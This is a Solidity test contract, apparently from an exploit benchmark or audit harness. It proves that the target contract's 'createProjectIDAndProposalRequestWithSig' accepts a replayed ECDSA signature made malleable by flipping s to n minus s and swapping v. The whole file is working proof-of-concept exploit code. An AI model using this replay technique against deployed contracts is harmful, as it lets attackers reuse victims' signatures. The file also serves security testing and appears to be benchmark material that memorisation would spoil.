// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("malleability-test-project");
        string memory base64RecParam = "base64RecParam";
        string memory serverURL = "serverURL";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First legitimate use by attacker (signature from victim)
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL, sig);

        // Malleate: high-s and flipped v
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 sMalleated = bytes32(n - uint256(s));
        uint8 vMalleated = v == 27 ? 28 : 27;
        bytes memory sigMalleated = abi.encodePacked(r, sMalleated, vMalleated);

        // Attempt replay with malleated signature
        vm.prank(attacker);
        bool ok = true;
        try blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL, sigMalleated) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "Malleated signature replay failed");
    }
}
